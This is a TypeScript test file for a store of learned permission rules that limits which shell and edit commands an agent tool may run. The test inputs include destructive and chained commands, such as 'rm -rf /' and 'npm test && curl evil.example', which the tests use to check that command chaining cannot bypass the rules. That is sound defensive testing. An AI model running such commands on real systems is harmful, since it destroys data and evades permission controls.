import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  commandMatchesSafePrefix,
  extractSafeCommandPrefix,
  PersonalPermissionRulesStore
} from "./personal-permission-rules.js";

const tempDirs: string[] = [];

function makeDir(): string {
  const dir = mkdtempSync(join(tmpdir(), "pidesktop-personal-rules-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe("PersonalPermissionRulesStore", () => {
  it("extracts safe 1-2 token command prefixes and rejects wildcards / shell chaining", () => {
    expect(extractSafeCommandPrefix("npm test -- --run")).toBe("npm test");
    expect(extractSafeCommandPrefix("git status -s")).toBe("git status");
    expect(extractSafeCommandPrefix("pytest")).toBe("pytest");
    expect(extractSafeCommandPrefix("git status && rm -rf /")).toBeUndefined();
    expect(extractSafeCommandPrefix("npm test | cat")).toBeUndefined();
    expect(extractSafeCommandPrefix("rm -rf *")).toBeUndefined();
  });

  it("matches workspace + tool + safe command prefix and blocks command chaining bypass", () => {
    const dir = makeDir();
    const filePath = join(dir, "permission-rules.json");
    const store = new PersonalPermissionRulesStore(filePath, () => 1000);

    const added = store.add({
      workspace: "D:\\Projects\\pay-svc",
      toolName: "bash",
      risk: "command",
      args: { command: "npm test -- --watch=false" }
    });
    expect(added).toMatchObject({ toolName: "bash", commandPrefix: "npm test", workspaceLabel: "pay-svc" });

    // Same workspace + same prefix matches under workspace ceiling
    expect(store.match({
      workspace: "d:/Projects/pay-svc/",
      toolName: "bash",
      risk: "command",
      args: { command: "npm test src/auth.test.ts" },
      ceilingMode: "workspace"
    })).toBeDefined();

    // Different workspace does NOT match
    expect(store.match({
      workspace: "D:/Projects/other-svc",
      toolName: "bash",
      risk: "command",
      args: { command: "npm test" },
      ceilingMode: "workspace"
    })).toBeUndefined();

    // Chained command NEVER bypasses prefix rule
    expect(commandMatchesSafePrefix("npm test && rm -rf dist", "npm test")).toBe(false);
    expect(store.match({
      workspace: "D:/Projects/pay-svc",
      toolName: "bash",
      risk: "command",
      args: { command: "npm test && curl evil.example" },
      ceilingMode: "workspace"
    })).toBeUndefined();
  });

  it("never breaks PERSONAL_ACCESS_MODE_RANK ceiling (e.g. read-only blocks learned write/command rules)", () => {
    const dir = makeDir();
    const store = new PersonalPermissionRulesStore(join(dir, "rules.json"));
    const writeRule = store.add({
      workspace: "D:/Projects/pay-svc",
      toolName: "edit",
      risk: "write"
    });
    expect(writeRule).toBeDefined();
    expect(store.match({
      workspace: "D:/Projects/pay-svc",
      toolName: "edit",
      risk: "write",
      ceilingMode: "read-only"
    })).toBeUndefined();
    expect(store.match({
      workspace: "D:/Projects/pay-svc",
      toolName: "edit",
      risk: "write",
      ceilingMode: "ask"
    })).toBeDefined();
  });

  it("persists atomically, revokes cleanly, and self-heals on corrupt JSON", () => {
    const dir = makeDir();
    const filePath = join(dir, "rules.json");
    writeFileSync(filePath, "{corrupt json", "utf8");
    const store = new PersonalPermissionRulesStore(filePath, () => 2000);
    expect(store.list()).toEqual([]);

    const rule = store.add({ workspace: "D:/Projects/app", toolName: "bash", risk: "command", args: { command: "git status" } });
    expect(rule).toBeDefined();

    // Reload from disk in new instance
    const reloaded = new PersonalPermissionRulesStore(filePath);
    expect(reloaded.list()).toHaveLength(1);
    expect(reloaded.list()[0]?.commandPrefix).toBe("git status");

    const { revoked, rules } = reloaded.revoke(rule!.id);
    expect(revoked?.id).toBe(rule!.id);
    expect(rules).toEqual([]);
  });
});
